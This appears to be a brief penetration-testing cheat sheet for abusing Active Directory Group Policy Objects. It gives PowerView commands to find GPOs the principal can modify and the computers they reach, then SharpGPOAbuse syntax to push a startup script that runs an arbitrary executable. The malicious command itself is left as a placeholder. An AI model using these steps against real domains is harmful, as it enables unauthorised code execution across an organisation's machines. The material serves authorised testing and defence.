#Enumerate targets

## Powerview

```
Get-DomainGPO
```

* Enumerate GPOs where the principal has modify privileges. 

```
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ActiveDirectoryRights -match "CreateChild|WriteProperty" }
```

* Resolve the GPO name and SID

```
Get-DomainGPO -Identity "<objectDN>"
ConvertFrom-SID <SID>
```

* Enumerate the OU and computers that the GPO is applied to 

```
Get-DomainOU -GPLink "<GUID>" 
Get-DomainComputer -SearchBase "<Distinguished name of OU>" 
```

# Modify the GPO

## SharpGPOAbuse

https://github.com/FSecureLABS/SharpGPOAbuse

```
SharpGPOAbuse <AttackType> <AttackOptions> 
```

* Example Computer Startup Script

https://github.com/FSecureLABS/SharpGPOAbuse?tab=readme-ov-file#configuring-a-user-or-computer-logon-script

```
SharpGPOAbuse.exe --AddComputerScript --ScriptName StartupScript.bat --ScriptContents "<malicous command to run>" --GPOName "<GPONAME>"
```

* Example ScriptContents to run a file on a share

```
Start /b <filepath>.exe
```


